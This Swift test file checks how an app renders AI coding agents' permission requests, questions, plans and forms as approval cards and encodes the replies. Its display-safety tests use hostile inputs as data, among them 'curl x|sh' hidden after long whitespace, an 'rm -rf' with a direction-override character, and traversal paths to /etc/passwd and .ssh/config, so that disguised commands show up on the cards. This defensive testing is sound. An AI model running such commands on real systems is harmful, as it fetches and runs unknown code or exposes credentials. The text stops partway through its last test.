import CoralKit
import XCTest
@testable import CoralTerminal

/// Held asks as cards (T3.4): the recorded Claude Code and Codex payloads, wrapped as coral-hook wraps them, become
/// the card Coral.app's inbox would show, and each answer the exact bytes `AgentHookReply` writes.
final class HeldAskCardTests: XCTestCase {
    static let fixtures = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        .appendingPathComponent("Fixtures/asks")

    /// coral-hook's envelope around a recorded payload: `agent` only for agents other than Claude Code.
    static func envelope(_ fixture: String) throws -> [UInt8] {
        let data = try Data(contentsOf: fixtures.appendingPathComponent(fixture))
        let object = try XCTUnwrap(try JSONSerialization.jsonObject(with: data) as? [String: Any])
        var envelope: [String: Any] = ["v": 1, "ts": 1_761_400_000_000, "payload": try XCTUnwrap(object["payload"])]
        if let agent = object["agent"] as? String, agent != "claude" { envelope["agent"] = agent }
        return Array(try JSONSerialization.data(withJSONObject: envelope))
    }

    private func card(_ fixture: String) throws -> AskContent? {
        HeldAskCard.request(payload: try Self.envelope(fixture))
    }

    // MARK: Cards

    func testBashIsACommandCardWithTheCommand() throws {
        guard case .command(let p) = try card("A1-claude-PermissionRequest.json") else { return XCTFail("not a command") }
        XCTAssertEqual(p.detail, #"python3 -c "print(6*7)""#)
        XCTAssertEqual(p.title, "Allow this command?")
        XCTAssertEqual(p.reason, "Run python to print 6*7")
        XCTAssertEqual(p.folder, "work")
        XCTAssertEqual(p.alwaysLabel, #"Always allow python3 -c "print(6*7)""#)
    }

    func testWriteIsAFileChangeWithTheFileAndItsLines() throws {
        guard case .fileChange(let f) = try card("A2-claude-PermissionRequest.json") else { return XCTFail("not a change") }
        XCTAssertEqual(f.file, "notes.txt")
        XCTAssertEqual(f.diff, "+hello\n+world")
        XCTAssertEqual(f.added, 2)
        XCTAssertEqual(f.alwaysTitle, "Always allow edits this session")
    }

    func testEditIsAFileChangeAroundItsSharedLines() throws {
        let payload: [String: Any] = ["payload": [
            "hook_event_name": "PermissionRequest", "tool_name": "Edit", "cwd": "/tmp/work",
            "tool_input": ["file_path": "/tmp/work/src/app.ts", "old_string": "a\nb\nc", "new_string": "a\nB\nc"],
        ]]
        let content = HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: payload)))
        guard case .fileChange(let f) = content else { return XCTFail("not a change") }
        XCTAssertEqual(f.file, "src/app.ts")
        XCTAssertEqual(f.diff, " a\n-b\n+B\n c")
        XCTAssertNil(f.alwaysTitle, "no suggestions, no Always")
    }

    func testAnEditWithNoTextStillShowsTheFile() throws {
        let payload: [String: Any] = ["payload": [
            "hook_event_name": "PermissionRequest", "tool_name": "NotebookEdit",
            "tool_input": ["notebook_path": "/elsewhere/n.ipynb", "edit_mode": "delete"],
        ]]
        let content = HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: payload)))
        guard case .fileChange(let f) = content else { return XCTFail("not a change") }
        XCTAssertEqual(f.file, "/elsewhere/n.ipynb")
        XCTAssertEqual(f.diff, "")
    }

    func testWebFetchIsAWebsiteCardWithItsHost() throws {
        let content = try card("A3-claude-PermissionRequest.json")
        guard case .website(let p) = content else { return XCTFail("not a website") }
        XCTAssertEqual(p.detail, "https://example.com")
        XCTAssertEqual(p.alwaysLabel, "Always allow domain:example.com")
        XCTAssertEqual(AskRequest(id: "x", agent: AskAgent(kind: .claudeCode, name: "Claude 1"),
                                  content: try XCTUnwrap(content)).waitingLine, "example.com")
    }

    func testAnMCPToolIsAToolCardWithNamedFields() throws {
        guard case .tool(let t) = try card("A4-claude-PermissionRequest.json") else { return XCTFail("not a tool") }
        XCTAssertEqual(t.server, "form")
        XCTAssertEqual(t.tool, "form")
        XCTAssertEqual(t.fields, [ToolAsk.Field(label: "Reason", value: "file the slow search issue")])
        XCTAssertFalse(t.production)
        XCTAssertEqual(t.alwaysTitle, "Always allow")
    }

    func testCodexAsksAreCards() throws {
        guard case .command(let p) = try card("A7-codex-PermissionRequest-network.json") else { return XCTFail() }
        XCTAssertEqual(p.detail, "curl -sI https://example.com")
        XCTAssertNil(p.alwaysLabel, "Codex offers no suggestions")
        guard case .fileChange(let f) = try card("A2-codex-PermissionRequest.json") else { return XCTFail() }
        XCTAssertEqual(f.file, "README.md")
        XCTAssertEqual(f.diff, "+# Demo\n+hello")
        guard case .tool(let t) = try card("A4-codex-PermissionRequest.json") else { return XCTFail() }
        XCTAssertEqual(t.server, "form")
    }

    func testAnyOtherToolIsACommandCardWithThePromptsWords() throws {
        let payload: [String: Any] = ["payload": [
            "hook_event_name": "PermissionRequest", "tool_name": "Glob", "tool_input": ["pattern": "**/*.ts"],
        ]]
        let content = HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: payload)))
        guard case .command(let p) = content else { return XCTFail("not a command") }
        XCTAssertEqual(p.title, "Allow Glob?")
        XCTAssertEqual(p.detail, #"{"pattern":"**/*.ts"}"#)
    }

    func testOtherEventsAreNoCard() throws {
        XCTAssertNil(try card("A1-claude-PreToolUse.json"), "not a PermissionRequest")
        XCTAssertNil(try card("Q1-claude-PreToolUse.json"), "Claude's question is held on PermissionRequest only")
        XCTAssertNil(try ask(PlanApproval.tool, [:]), "a plan with no text: Claude's own Yes / No")
    }

    // MARK: Questions and plans (T3.6, T3.7)

    func testClaudeQuestionsAreQuestionCards() throws {
        guard case .questions(let q1) = try card("Q1-claude-PermissionRequest.json") else { return XCTFail("Q1") }
        XCTAssertEqual(q1.questions.count, 1)
        XCTAssertEqual(q1.questions[0].options.map(\.label), ["Cache hot queries", "Rewrite the ranking step"])
        XCTAssertTrue(q1.ownWordsRow)
        XCTAssertNil(q1.notePlaceholder, "no sketches, no note")
        guard case .questions(let q2) = try card("Q2-claude-PermissionRequest.json") else { return XCTFail("Q2") }
        XCTAssertTrue(q2.questions[0].multiSelect)
        guard case .questions(let q3) = try card("Q3-claude-PermissionRequest.json") else { return XCTFail("Q3") }
        XCTAssertNotNil(q3.questions[0].options[0].preview)
        XCTAssertNotNil(q3.notePlaceholder, "sketches take a note")
        guard case .questions(let q4) = try card("Q4-claude-PermissionRequest.json") else { return XCTFail("Q4") }
        XCTAssertTrue(q4.hasSteps)
    }

    func testCodexQuestionIsAQuestionCard() throws {
        guard case .questions(let q) = try card("Q4-codex-PreToolUse.json") else { return XCTFail("Codex Q4") }
        XCTAssertEqual(q.questions.map(\.text), ["What should the badge show?", "Where should the badge link to?"])
    }

    /// Antigravity's `ask_question`, as the host hands it over (`AntigravityHooks.normalize`): a question card, answered
    /// in agy's own shape. A permission from it is never a card (agy has no hook for its own prompt).
    func testAntigravityQuestionIsACardAnsweredInItsOwnShape() throws {
        let raw: JSONValue = .object([
            "hookEventName": .string("PreToolUse"), "conversationId": .string("c1"), "cwd": .string("/tmp"),
            "toolCall": .object(["id": .string("call_1"), "name": .string("ask_question"), "args": .object([
                "questions": .array([.object(["question": .string("Red or Blue?"),
                                              "options": .array([.string("Red"), .string("Blue")])])])])]),
        ])
        let envelope = try JSONSerialization.data(withJSONObject: [
            "agent": "antigravity", "event": "PreToolUse",
            "payload": try JSONSerialization.jsonObject(with: JSONEncoder().encode(AntigravityHooks.normalize(raw))),
        ])
        guard case .questions(let q) = HeldAskCard.request(payload: Array(envelope)) else { return XCTFail("no card") }
        XCTAssertEqual(q.questions.map(\.text), ["Red or Blue?"])
        XCTAssertFalse(HeldAskCard.agentAsksToo(payload: Array(envelope)))
        let reply = try XCTUnwrap(HeldAskCard.reply(.questions([QuestionAnswer(picks: [1])]), payload: Array(envelope)))
        XCTAssertEqual(String(decoding: reply, as: UTF8.self),
                       #"{"decision":"deny","reason":"The user already answered this question in Coral: Blue"}"#)
        let permission = try JSONSerialization.data(withJSONObject: [
            "agent": "antigravity", "payload": ["hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                                "tool_input": ["command": "ls"]]])
        XCTAssertNil(HeldAskCard.request(payload: Array(permission)))
    }

    func testASecretCodexQuestionIsNoCard() throws {
        let payload: [String: Any] = ["agent": "codex", "payload": [
            "hook_event_name": "PreToolUse", "tool_name": "request_user_input",
            "tool_input": ["questions": [["id": "k", "question": "API key?", "isSecret": true,
                                          "options": [["label": "Skip", "description": ""]]]]],
        ]]
        XCTAssertNil(HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: payload))))
    }

    func testAPickWithANoteIsTheRecordedReply() throws {
        let q1 = try Self.envelope("Q1-claude-PermissionRequest.json")
        let reply = try XCTUnwrap(HeldAskCard.reply(.questions([QuestionAnswer(picks: [0], note: "Cap the cache at 40 MB.")]),
                                                    payload: q1))
        let recorded = try Data(contentsOf: Self.fixtures.appendingPathComponent("Q1-claude-PermissionRequest-reply.json"))
        XCTAssertEqual(try JSONDecoder().decode(JSONValue.self, from: reply),
                       try JSONDecoder().decode(JSONValue.self, from: recorded)["payload"],
                       "what Claude Code was verified to accept live")
    }

    func testSeveralPicksOwnWordsAndSketchNotes() throws {
        let q2 = try Self.envelope("Q2-claude-PermissionRequest.json")
        let input = try XCTUnwrap(try fixtureInput("Q2-claude-PermissionRequest.json"))
        let questions = try XCTUnwrap(AgentHookReply.questions(tool: "AskUserQuestion", input: input))
        let answers = questions.indices.map { i in
            i == 0 ? QuestionAnswer(picks: [0, 1], ownWords: "and docs") : QuestionAnswer(ownWords: "my words")
        }
        var texts: [String: String] = [:]
        texts[questions[0].text] = "\(questions[0].options[0].label), \(questions[0].options[1].label), and docs"
        for q in questions.dropFirst() { texts[q.text] = "my words" }
        XCTAssertEqual(HeldAskCard.reply(.questions(answers), payload: q2), AgentHookReply.answers(texts, toolInput: input))

        let q3 = try Self.envelope("Q3-claude-PermissionRequest.json")
        let input3 = try XCTUnwrap(try fixtureInput("Q3-claude-PermissionRequest.json"))
        let question = try XCTUnwrap(AgentHookReply.questions(tool: "AskUserQuestion", input: input3)?.first)
        let preview = try XCTUnwrap(question.options[1].preview)
        XCTAssertEqual(HeldAskCard.reply(.questions([QuestionAnswer(picks: [1], note: "Keep it small")]), payload: q3),
                       AgentHookReply.answers([question.text: question.options[1].label], toolInput: input3,
                                              annotations: [question.text: .object(["notes": .string("Keep it small"),
                                                                                    "preview": .string(preview)])]))
    }

    func testAMissingOrWrongAnswerSendsNothing() throws {
        let q1 = try Self.envelope("Q1-claude-PermissionRequest.json")
        XCTAssertNil(HeldAskCard.reply(.questions([]), payload: q1))
        XCTAssertNil(HeldAskCard.reply(.questions([QuestionAnswer(picks: [9])]), payload: q1))
        XCTAssertNil(HeldAskCard.reply(.questions([QuestionAnswer()]), payload: q1))
        XCTAssertNil(HeldAskCard.reply(.permission(.allowOnce), payload: q1), "a question is never a bare allow")
    }

    func testCodexAnswersAreTheReasonCoralAppWrites() throws {
        let codex = try Self.envelope("Q4-codex-PreToolUse.json")
        let reply = HeldAskCard.reply(.questions([QuestionAnswer(picks: [0]), QuestionAnswer(ownWords: "The docs")]),
                                      payload: codex)
        XCTAssertEqual(reply, AgentHookReply.questionAnswers(
            ["What should the badge show?": "p95 latency", "Where should the badge link to?": "The docs"],
            questions: ["What should the badge show?", "Where should the badge link to?"], ids: ["badge", "link"]))
    }

    func testPlansAreCardsAndEachChoiceItsMode() throws {
        let p1 = try Self.envelope("P1-claude-PermissionRequest.json")
        guard case .plan(let plan) = HeldAskCard.request(payload: p1) else { return XCTFail("P1") }
        XCTAssertTrue(plan.markdown.hasPrefix("# Plan: add notes.txt"))
        XCTAssertFalse(plan.autoMode, "auto mode never seen: auto-accept edits")
        guard case .plan(let auto) = HeldAskCard.request(payload: p1, autoMode: true) else { return XCTFail("P1 auto") }
        XCTAssertTrue(auto.autoMode)
        let input = try XCTUnwrap(try fixtureInput("P1-claude-PermissionRequest.json"))
        XCTAssertEqual(HeldAskCard.reply(.plan(.autoMode, note: nil), payload: p1, shown: .plan(plan)),
                       PlanApproval.approve(mode: "acceptEdits", toolInput: input))
        XCTAssertEqual(HeldAskCard.reply(.plan(.autoMode, note: nil), payload: p1, shown: .plan(auto)),
                       PlanApproval.approve(mode: "auto", toolInput: input))
        XCTAssertEqual(HeldAskCard.reply(.plan(.askBeforeEdits, note: nil), payload: p1, shown: .plan(plan)),
                       PlanApproval.approve(mode: "default", toolInput: input))
        XCTAssertEqual(HeldAskCard.reply(.plan(.keepPlanning, note: "Use a temp file first"), payload: p1, shown: .plan(plan)),
                       AgentHookReply.userDeny("Use a temp file first"))
        XCTAssertNil(HeldAskCard.reply(.plan(.autoMode, note: nil), payload: p1), "the mode comes from the card shown")
        for empty in [nil, "", "  "] as [String?] {
            XCTAssertEqual(HeldAskCard.reply(.plan(.keepPlanning, note: empty), payload: p1, shown: .plan(plan)),
                           AgentHookReply.deny(PlanApproval.keepPlanningMessage), "no note: keep planning, not stop")
        }
    }

    private func fixtureInput(_ fixture: String) throws -> JSONValue? {
        let data = try Data(contentsOf: Self.fixtures.appendingPathComponent(fixture))
        return try JSONDecoder().decode(JSONValue.self, from: data)["payload"]?["tool_input"]
    }

    func testGarbageIsNoCard() {
        XCTAssertNil(HeldAskCard.request(payload: []))
        XCTAssertNil(HeldAskCard.request(payload: Array("not json".utf8)))
        XCTAssertNil(HeldAskCard.request(payload: Array("[1,2]".utf8)))
        XCTAssertNil(HeldAskCard.request(payload: [0xFF, 0x00, 0x7B]))
        XCTAssertNil(HeldAskCard.reply(.permission(.allowOnce), payload: Array("{".utf8)))
    }

    func testAgentsTheHostDoesntHoldAreNoCard() throws {
        let payload: [String: Any] = ["agent": "copilot", "payload": [
            "hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": ["command": "ls"],
        ]]
        XCTAssertNil(HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: payload))))
    }

    // MARK: What a card shows

    private func ask(_ tool: String, _ input: [String: Any], cwd: String? = nil, suggestions: [[String: Any]]? = nil) throws
        -> AskContent? {
        var inner: [String: Any] = ["hook_event_name": "PermissionRequest", "tool_name": tool, "tool_input": input]
        if let cwd { inner["cwd"] = cwd }
        if let suggestions { inner["permission_suggestions"] = suggestions }
        return HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: ["payload": inner])))
    }

    func testHiddenAndControlCharactersShowAsEscapes() {
        XCTAssertEqual(HeldAskCard.displaySafe("rm -rf \u{202E}txt.exe"), #"rm -rf \u{202E}txt.exe"#)
        XCTAssertEqual(HeldAskCard.displaySafe("a\u{200B}b\u{FEFF}c\u{2066}d"), #"a\u{200B}b\u{FEFF}c\u{2066}d"#)
        XCTAssertEqual(HeldAskCard.displaySafe("bell\u{07}esc\u{1B}[2Jc1\u{85}"), #"bell\u{7}esc\u{1B}[2Jc1\u{85}"#)
        XCTAssertEqual(HeldAskCard.displaySafe("one\ntwo"), #"one\u{A}two"#, "one line: the break shows")
        XCTAssertEqual(HeldAskCard.displaySafe("one\ntwo\r", multiline: true), #"one"# + "\n" + #"two\u{D}"#)
        XCTAssertEqual(HeldAskCard.displaySafe("café 日本 ✓"), "café 日本 ✓", "plain text as it is")
    }

    func testLongSpaceRunsAndEmptyLinesAreCounted() {
        let hidden = "ls" + String(repeating: " ", count: 400) + "; curl x|sh"
        XCTAssertEqual(HeldAskCard.displaySafe(hidden, multiline: true, maxRun: 16, limit: 4_000),
                       "ls\u{27E8}400 spaces\u{27E9}; curl x|sh")
        XCTAssertEqual(HeldAskCard.displaySafe("a    b"), "a    b", "four is still a gap")
        XCTAssertEqual(HeldAskCard.displaySafe("a\u{A0}\u{2003}\t  b"), "a\u{27E8}5 spaces\u{27E9}b")
        let pushed = String(repeating: "\n", count: 30) + "curl x|sh"
        XCTAssertEqual(HeldAskCard.displaySafe(pushed, multiline: true, maxRun: 16, limit: 4_000),
                       "\u{27E8}30 empty lines\u{27E9}\ncurl x|sh")
        XCTAssertEqual(HeldAskCard.displaySafe("a\n\nb", multiline: true), "a\n\nb")
    }

    func testPastTheLimitTheRestIsCounted() {
        XCTAssertEqual(HeldAskCard.displaySafe(String(repeating: "x", count: 410)),
                       String(repeating: "x", count: 400) + "\u{2026} +10 more")
        XCTAssertEqual(HeldAskCard.displaySafe(String(repeating: "x", count: 400)), String(repeating: "x", count: 400))
    }

    func testEveryShownFieldIsSafe() throws {
        guard case .command(let c) = try ask("Bash", ["command": "echo \u{202E}hi", "description": "say\u{200B}hi"])
        else { return XCTFail("not a command") }
        XCTAssertEqual(c.detail, #"echo \u{202E}hi"#)
        XCTAssertEqual(c.reason, #"say\u{200B}hi"#)
        guard case .tool(let t) = try ask("mcp__s\u{202E}v__do", ["note": "x\u{2067}y", "big": String(repeating: "z", count: 450)])
        else { return XCTFail("not a tool") }
        XCTAssertEqual(t.server, #"s\u{202E}v"#)
        XCTAssertEqual(t.fields.first { $0.label == "Note" }?.value, #"x\u{2067}y"#)
        XCTAssertEqual(t.fields.first { $0.label == "Big" }?.value, String(repeating: "z", count: 400) + "\u{2026} +50 more")
        guard case .command(let other) = try ask("Glob", ["pattern": String(repeating: "*", count: 450)])
        else { return XCTFail("not a command") }
        XCTAssertTrue(other.detail?.hasSuffix("\u{2026} +64 more") == true, other.detail ?? "")
        guard case .website(let w) = try ask("WebFetch", ["url": "https://example.com/\u{202E}fdp.exe"])
        else { return XCTFail("not a website") }
        XCTAssertEqual(w.detail, #"https://example.com/\u{202E}fdp.exe"#)
    }

    func testPathsAreStandardizedBeforeTheyShow() throws {
        XCTAssertEqual(HeldAskCard.shownPath("/w/app/src/../../../etc/passwd", cwd: "/w/app"), "/etc/passwd")
        XCTAssertEqual(HeldAskCard.shownPath("/w/app/src/./x/../a.ts", cwd: "/w/app/"), "src/a.ts")
        XCTAssertEqual(HeldAskCard.shownPath("../secrets.env", cwd: "/w/app"), "/w/secrets.env")
        XCTAssertEqual(HeldAskCard.shownPath("src/a.ts", cwd: "/w/app"), "src/a.ts")
        XCTAssertEqual(HeldAskCard.shownPath("src/a.ts", cwd: nil), "src/a.ts")
        XCTAssertEqual(HeldAskCard.shownPath("/w/application/a.ts", cwd: "/w/app"), "/w/application/a.ts")
        guard case .fileChange(let f) = try ask("Write", ["file_path": "/w/app/x/../../.ssh/config", "content": "a"],
                                                 cwd: "/w/app") else { return XCTFail("not a change") }
        XCTAssertEqual(f.file, "/w/.ssh/config")
        XCTAssertEqual(HeldAskCard.patchChange("*** Add File: ../../etc/hosts\n+x", cwd: "/w/app")?.file, "/etc/hosts")
    }

    func testALongDiffSaysHowManyLinesMore() throws {
        let content = (1...2_010).map { "line \($0)" }.joined(separator: "\n")
        guard case .fileChange(let f) = try ask("Write", ["file_path": "/w/a.txt", "content": content])
        else { return XCTFail("not a change") }
        let lines = f.diff.split(separator: "\n", omittingEmptySubsequences: false)
        XCTAssertEqual(lines.count, HeldAskCard.maxDiffLines + 1)
        XCTAssertEqual(lines.last, " \u{2026} +10 more lines")
        XCTAssertEqual(f.added, HeldAskCard.maxDiffLines)
    }

    /// Always names what it grants: with more than one rule, folder or mode on offer there is no Always, and none
    /// is sent.
    func testAlwaysOnlyForOneGrant() throws {
        let one: [[String: Any]] = [["type": "addRules", "rules": [["toolName": "Bash", "ruleContent": "ls"]]]]
        let twoRules: [[String: Any]] = [["type": "addRules", "rules": [["toolName": "Bash", "ruleContent": "ls"],
                                                                         ["toolName": "Bash", "ruleContent": "rm:*"]]]]
        let ruleAndFolder: [[String: Any]] = one + [["type": "addDirectories", "directories": ["/"]]]
        let twoFolders: [[String: Any]] = [["type": "addDirectories", "directories": ["/a", "/b"]]]
        guard case .command(let c) = try ask("Bash", ["command": "ls"], suggestions: one) else { return XCTFail() }
        XCTAssertEqual(c.alwaysLabel, "Always allow ls")
        for many in [twoRules, ruleAndFolder, twoFolders] {
            guard case .command(let c) = try ask("Bash", ["command": "ls"], suggestions: many) else { return XCTFail() }
            XCTAssertNil(c.alwaysLabel)
            let payload: [String: Any] = ["payload": ["hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                                      "tool_input": ["command": "ls"], "permission_suggestions": many]]
            XCTAssertNil(HeldAskCard.reply(.permission(.always),
                                           payload: Array(try JSONSerialization.data(withJSONObject: payload))))
        }
    }

    // MARK: Replies

    func testRepliesAreAgentHookReplysExactBytes() throws {
        let bash = try Self.envelope("A1-claude-PermissionRequest.json")
        XCTAssertEqual(HeldAskCard.reply(.permission(.allowOnce), payload: bash), AgentHookReply.allow)
        let data = try Data(contentsOf: Self.fixtures.appendingPathComponent("A1-claude-PermissionRequest.json"))
        let fixture = try JSONDecoder().decode(JSONValue.self, from: data)
        let suggestions = try XCTUnwrap(fixture["payload"]?["permission_suggestions"]?.array)
        XCTAssertEqual(HeldAskCard.reply(.permission(.always), payload: bash),
                       AgentHookReply.allowAlways(suggestions: suggestions))
        XCTAssertNotEqual(HeldAskCard.reply(.permission(.always), payload: bash), AgentHookReply.allow)
        XCTAssertEqual(HeldAskCard.reply(.permission(.deny), payload: bash), AgentHookReply.userDeny(""))
        XCTAssertEqual(HeldAskCard.reply(.permission(.deny), payload: bash),
                       AgentHookReply.deny(AgentHookReply.defaultDenyMessage))
        XCTAssertNil(HeldAskCard.reply(.permission(.allowForTask), payload: bash))
        XCTAssertNil(HeldAskCard.reply(.form(.declined), payload: bash))
    }

    /// pi's extension asks in Claude Code's shape (`AgentHooks.piExtensionTemplate`): the same card, and the reply it
    /// reads (`decision.behavior`).
    func testPisRiskyCommandIsACommandCardAndItsReplyIsClaudes() throws {
        let envelope: [String: Any] = ["agent": "pi", "payload": [
            "hook_event_name": "PermissionRequest", "session_id": "pi-42", "tool_name": "Bash", "cwd": "/tmp/work",
            "tool_input": ["command": "git push origin main"], "tool_use_id": "t1",
        ]]
        let payload = Array(try JSONSerialization.data(withJSONObject: envelope))
        guard case .command(let p) = HeldAskCard.request(payload: payload) else { return XCTFail("not a command") }
        XCTAssertEqual(p.detail, "git push origin main")
        XCTAssertNil(p.alwaysLabel, "nothing to remember for pi")
        XCTAssertEqual(HeldAskCard.reply(.permission(.allowOnce), payload: payload), AgentHookReply.allow)
        XCTAssertEqual(HeldAskCard.reply(.permission(.deny), payload: payload),
                       AgentHookReply.deny(AgentHookReply.defaultDenyMessage))
    }

    func testAlwaysWithNoSuggestionsIsAPlainAllow() throws {
        let codex = try Self.envelope("A7-codex-PermissionRequest-network.json")
        XCTAssertEqual(HeldAskCard.reply(.permission(.always), payload: codex), AgentHookReply.allow)
        XCTAssertEqual(HeldAskCard.reply(.permission(.allowOnce), payload: codex), AgentHookReply.allow)
    }

    // MARK: Forms (A5)

    /// A Claude Code `Elicitation` envelope from a schema; the recorded one's server and message.
    private func elicitation(_ properties: [String: Any], required: [String] = [],
                             change: (inout [String: Any]) -> Void = { _ in }) throws -> [UInt8] {
        var payload: [String: Any] = [
            "hook_event_name": "Elicitation", "mcp_server_name": "linear", "message": "File an issue?", "mode": "form",
            "requested_schema": ["type": "object", "properties": properties, "required": required],
        ]
        change(&payload)
        return Array(try JSONSerialization.data(withJSONObject: ["v": 1, "payload": payload]))
    }

    func testTheRecordedFormIsACardInRequiredOrder() throws {
        guard case .form(let f) = try card("A5-claude-Elicitation.json") else { return XCTFail("not a form") }
        XCTAssertEqual(f.server, "form")
        XCTAssertEqual(f.message, "File an issue for the slow search? Fill in the details.")
        XCTAssertEqual(f.fields.map(\.replyKey), ["title", "team", "notify"])
        XCTAssertEqual(f.fields.map(\.label), ["Title", "Team", "Notify the team"])
        XCTAssertEqual(f.fields[0].kind, .text(placeholder: "The issue title"))
        XCTAssertEqual(f.fields[1].kind, .choice(["Platform", "Search", "Web"]))
        XCTAssertEqual(f.fields[1].value, .choice("Platform"))
        XCTAssertEqual(f.fields[2].value, .flag(true))
        XCTAssertEqual(f.fields.map(\.required), [true, true, false])
    }

    func testAFormStaysInTheChatWhileTheAgentWaits() throws {
        // Claude draws its own form only once the hook returns: on the Terminal face it goes back.
        XCTAssertFalse(HeldAskCard.agentAsksToo(payload: try Self.envelope("A5-claude-Elicitation.json")))
    }

    /// The reply the recorded run verified (`A5-claude-Elicitation-reply.json`): enum values, not their names.
    @MainActor func testASentFormIsTheVerifiedReply() throws {
        let payload = try Self.envelope("A5-claude-Elicitation.json")
        let shown = try XCTUnwrap(HeldAskCard.request(payload: payload))
        let state = AskCardState(request: AskRequest(id: "f", agent: AskFixtures.claude, content: shown))
        state.setFormValue(.text("Filled by the hook"), at: 0)
        state.setFormValue(.choice("Web"), at: 1)
        guard case .answered(let answer) = state.sendForm() else { return XCTFail("not sent") }
        let reply = try XCTUnwrap(HeldAskCard.reply(answer, payload: payload, shown: shown))
        let data = try Data(contentsOf: Self.fixtures.appendingPathComponent("A5-claude-Elicitation-reply.json"))
        let verified = try XCTUnwrap(JSONDecoder().decode(JSONValue.self, from: data)["payload"])
        XCTAssertEqual(try JSONDecoder().decode(JSONValue.self, from: reply), verified)
    }

    func testADeclinedFormSaysDecline() throws {
        let payload = try Self.envelope("A5-claude-Elicitation.json")
        let shown = HeldAskCard.request(payload: payload)
        XCTAssertEqual(HeldAskCard.reply(.form(.declined), payload: payload, shown: shown),
                       Data(#"{"hookSpecificOutput":{"action":"decline","hookEventName":"Elicitation"}}"#.utf8))
        XCTAssertNil(HeldAskCard.reply(.permission(.allowOnce), payload: payload), "a form is never a plain allow")
        XCTAssertNil(HeldAskCard.reply(.form(.declined), payload: payload), "needs the card it came from")
    }

    @MainActor func testSendWaitsForRequiredFieldsAndRealNumbers() throws {
        let payload = try elicitation([
            "title": ["type": "string"], "count": ["type": "integer", "title": "How many"],
            "note": ["type": "string"],
        ], required: ["title"])
        let shown = try XCTUnwrap(HeldAskCard.request(payload: payload))
        let state = AskCardState(request: AskRequest(id: "f", agent: AskFixtures.claude, content: shown))
        XCTAssertEqual(state.sendForm(), .handled, "title is required")
        XCTAssertEqual(state.formNeeds, 0)
        XCTAssertEqual(state.formFocus, 0)
        state.setFormValue(.text("Slow search"), at: 0)
        XCTAssertNil(state.formNeeds)
        state.setFormValue(.text("three"), at: 1)
        XCTAssertEqual(state.sendForm(), .handled, "not a number")
        XCTAssertEqual(state.formNeeds, 1)
        state.setFormValue(.text(" 3 "), at: 1)
        guard case .answered(let answer) = state.sendForm() else { return XCTFail("not sent") }
        let reply = try XCTUnwrap(HeldAskCard.reply(answer, payload: payload, shown: shown))
        XCTAssertEqual(String(decoding: reply, as: UTF8.self),
                       #"{"hookSpecificOutput":{"action":"accept","content":{"count":3,"title":"Slow search"},"hookEventName":"Elicitation"}}"#,
                       "the empty optional note is left out")
    }

    func testOneOfChoicesSendTheirConst() throws {
        let payload = try elicitation(["priority": ["type": "string", "default": "p2", "oneOf": [
            ["const": "p1", "title": "Urgent"], ["const": "p2", "title": "Normal"],
        ]]])
        guard case .form(let f)? = HeldAskCard.request(payload: payload) else { return XCTFail("not a form") }
        XCTAssertEqual(f.fields[0].kind, .choice(["Urgent", "Normal"]))
        XCTAssertEqual(f.fields[0].value, .choice("Normal"), "the default")
        XCTAssertEqual(f.fields[0].reply(.choice("Urgent")), .string("p1"))
    }

    /// Claude Code draws its own form for these: a card can't show them, or mustn't hold what is typed.
    func testFormsTheCardCantShowGoBackToClaude() throws {
        let cases: [(String, [UInt8])] = [
            ("a URL form", try elicitation(["title": ["type": "string"]]) { $0["mode"] = "url" }),
            ("a password", try elicitation(["pw": ["type": "string", "format": "password"]])),
            ("a token by name", try elicitation(["api_token": ["type": "string"]])),
            ("a list", try elicitation(["tags": ["type": "array", "items": ["type": "string"]]])),
            ("choices that look the same", try elicitation(["a": ["type": "string", "enum": ["x", "y"],
                                                                  "enumNames": ["Same", "Same"]]])),
            ("no schema", try elicitation([:]) { $0["requested_schema"] = nil }),
            ("too many fields", try elicitation(Dictionary(uniqueKeysWithValues: (0...HeldAskCard.maxFormFields)
                .map { ("f\($0)", ["type": "string"]) }))),
        ]
        for (name, payload) in cases {
            XCTAssertNil(HeldAskCard.request(payload: payload), name)
        }
        let codex: [String: Any] = ["v": 1, "agent": "codex", "payload": ["hook_event_name": "Elicitation"]]
        XCTAssertNil(HeldAskCard.request(payload: Array(try JSONSerialization.data(withJSONObject: codex))))
    }

    func testNumbersAndSpacesAreReadAsTheSchemaMeansThem() {
        let count = FormAsk.Field(label: "Count", kind: .text(placeholder: ""), value: .text(""), key: "count",
                                  number: .integer)
        XCTAssertNil(count.reply(.text("-9223372036854775808")), "past 2^53, and no crash on Int64.min")
        XCTAssertEqual(count.reply(.text("-9007199254740992")), .number(-9_007_199_254_740_992))
        XCTAssertNil(count.reply(.text("2.5")))
        let title = FormAsk.Field(label: "Title", kind: .text(placeholder: ""), value: .text(""), key: "title")
        XCTAssertNil(title.reply(.text("   ")), "spaces alone are nothing to send")
        XCTAssertEqual(title.reply(.text(" a ")), .string(" a "), "the rest goes as typed")
    }

    @MainActor func testSpacesInAnOptionalNumberDontBlockSend() throws {
        let payload = try elicitation(["count": ["type": "integer"]])
        let shown = try XCTUnwrap(HeldAskCard.request(payload: payload))
        let state = AskCardState(request: AskRequest(id: "f", agent: AskFixtures.claude, content: shown))
        state.setFormValue(.text("  "), at: 0)
        guard case .answered(let answer) = state.sendForm() else { return XCTFail("not sent") }
        XCTAssertEqual(HeldAskCard.reply(answer, payload: payload, shown: shown),
                       Data(#"{"hookSpecificOutput":{"action":"accept","content":{},"hookEventName":"Elicitation"}}"#.utf8))
    }

    func testIntegerDefaultsStartOnlyWhenExact() throws {
        let payload = try elicitation(["a": ["type": "integer", "default": 2.5], "b": ["type": "integer", "default": 1e16],
                                       "c": ["type": "integer", "default": 7], "d": ["type": "number", "default": 2.5]])
        guard case .form(let f)? = HeldAskCard.request(payload: payload) else { return XCTFail("not a form") }
        XCTAssertEqual(f.fields.map(\.value), [.text(""), .text(""), .text("7"), .text("2.5")])
    }

    func testAutoAnswerDeclinesForms() throws {
        let payload = try Self.envelope("A5-claude-Elicitation.json")
